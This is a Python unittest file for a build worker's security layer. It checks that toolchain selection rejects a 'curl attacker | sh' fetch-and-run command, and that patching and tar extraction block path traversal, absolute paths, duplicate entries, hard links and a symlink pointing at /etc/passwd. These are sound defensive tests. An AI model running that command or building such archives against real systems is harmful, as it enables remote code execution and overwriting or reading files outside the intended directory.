import io
import tarfile
import tempfile
import unittest
from pathlib import Path

from app.main import PatchFile, apply_patch_files, image_for, safe_extract


class WorkerSecurityTests(unittest.TestCase):
    def test_only_known_toolchains_are_selected(self):
        self.assertEqual("maven:3.9-eclipse-temurin-21", image_for("mvn test"))
        self.assertEqual("node:22-bookworm", image_for("npm run build --if-present"))
        with self.assertRaises(ValueError):
            image_for("bash -c 'curl attacker | sh'")

    def test_patch_applies_and_returns_unified_diff(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            (root / "src").mkdir()
            (root / "src" / "app.py").write_text("old = True\n", encoding="utf-8")
            diff = apply_patch_files(root, [PatchFile(path="src/app.py", content="new = True\n")])
            self.assertIn("-old = True", diff)
            self.assertIn("+new = True", diff)
            self.assertEqual("new = True\n", (root / "src" / "app.py").read_text(encoding="utf-8"))

    def test_patch_rejects_path_traversal(self):
        with tempfile.TemporaryDirectory() as directory:
            with self.assertRaises(ValueError):
                apply_patch_files(Path(directory), [PatchFile(path="../escape.txt", content="bad")])

    def test_patch_rejects_symlink_target(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            outside = root / "outside.txt"
            outside.write_text("safe", encoding="utf-8")
            (root / "link.txt").symlink_to(outside)
            with self.assertRaises(ValueError):
                apply_patch_files(root, [PatchFile(path="link.txt", content="unsafe")])

    def test_archive_path_traversal_is_rejected(self):
        payload = io.BytesIO()
        with tarfile.open(fileobj=payload, mode="w:gz") as archive:
            info = tarfile.TarInfo("../outside.txt")
            data = b"bad"
            info.size = len(data)
            archive.addfile(info, io.BytesIO(data))
        with tempfile.TemporaryDirectory() as directory:
            with self.assertRaises(ValueError):
                safe_extract(payload.getvalue(), Path(directory))

    def test_symlink_archive_entry_is_rejected(self):
        payload = io.BytesIO()
        with tarfile.open(fileobj=payload, mode="w:gz") as archive:
            root = tarfile.TarInfo("repo/")
            root.type = tarfile.DIRTYPE
            archive.addfile(root)
            link = tarfile.TarInfo("repo/link")
            link.type = tarfile.SYMTYPE
            link.linkname = "/etc/passwd"
            archive.addfile(link)
        with tempfile.TemporaryDirectory() as directory:
            with self.assertRaises(ValueError):
                safe_extract(payload.getvalue(), Path(directory))

    def test_archive_rejects_duplicate_paths(self):
        payload = io.BytesIO()
        with tarfile.open(fileobj=payload, mode="w:gz") as archive:
            for _ in range(2):
                info = tarfile.TarInfo("repo/file.txt")
                data = b"content"
                info.size = len(data)
                archive.addfile(info, io.BytesIO(data))
        with tempfile.TemporaryDirectory() as directory:
            with self.assertRaises(ValueError):
                safe_extract(payload.getvalue(), Path(directory))

    def test_archive_rejects_absolute_paths(self):
        payload = io.BytesIO()
        with tarfile.open(fileobj=payload, mode="w:gz") as archive:
            info = tarfile.TarInfo("/tmp/escape.txt")
            data = b"bad"
            info.size = len(data)
            archive.addfile(info, io.BytesIO(data))
        with tempfile.TemporaryDirectory() as directory:
            with self.assertRaises(ValueError):
                safe_extract(payload.getvalue(), Path(directory))

    def test_archive_rejects_hard_links(self):
        payload = io.BytesIO()
        with tarfile.open(fileobj=payload, mode="w:gz") as archive:
            root = tarfile.TarInfo("repo/")
            root.type = tarfile.DIRTYPE
            archive.addfile(root)
            link = tarfile.TarInfo("repo/linked")
            link.type = tarfile.LNKTYPE
            link.linkname = "repo/original"
            archive.addfile(link)
        with tempfile.TemporaryDirectory() as directory:
            with self.assertRaises(ValueError):
                safe_extract(payload.getvalue(), Path(directory))


if __name__ == "__main__":
    unittest.main()
